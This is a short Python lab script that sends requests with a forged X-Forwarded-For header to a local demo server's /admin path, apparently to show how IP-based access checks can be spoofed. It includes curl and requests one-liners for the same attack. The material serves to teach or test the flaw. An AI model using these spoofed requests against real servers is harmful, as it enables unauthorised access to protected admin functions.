"""
Sends requests to the LOCAL demo server with a forged X-Forwarded-For header.

Start the server first (other terminal):  python3 server.py
Then run:                                 python3 spoof.py

curl equivalent of every request below:
    curl -H "X-Forwarded-For: 10.0.0.5" http://127.0.0.1:8080/admin

'requests' library equivalent (pip install requests):
    import requests
    r = requests.get("http://127.0.0.1:8080/admin",
                     headers={"X-Forwarded-For": "10.0.0.5"})
    print(r.status_code, r.text)
"""
import os
import urllib.error
import urllib.request

BASE = os.environ.get("BASE", "http://127.0.0.1:8080")  # localhost lab only


def send(path, xff=None, label=""):
    req = urllib.request.Request(BASE + path)
    if xff is not None:
        req.add_header("X-Forwarded-For", xff)  # <-- the forged header ("curl -H")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            print(f"{label:<42} -> HTTP {r.status}  {r.read().decode().strip()}")
    except urllib.error.HTTPError as e:
        print(f"{label:<42} -> HTTP {e.code}  {e.read().decode().strip()}")


print(f"Target: {BASE}   (curl -H 'X-Forwarded-For: <ip>' {BASE}/admin)\n")

send("/", label="GET /            (no header)")
send("/admin", label="GET /admin       (no header)")
send("/admin", xff="10.0.0.5", label="GET /admin  XFF: 10.0.0.5   <- spoofed!")
send("/admin", xff="1.2.3.4", label="GET /admin  XFF: 1.2.3.4")
send("/admin", xff="10.0.0.5, 203.0.113.9", label="GET /admin  XFF: 10.0.0.5, 203.0.113.9")
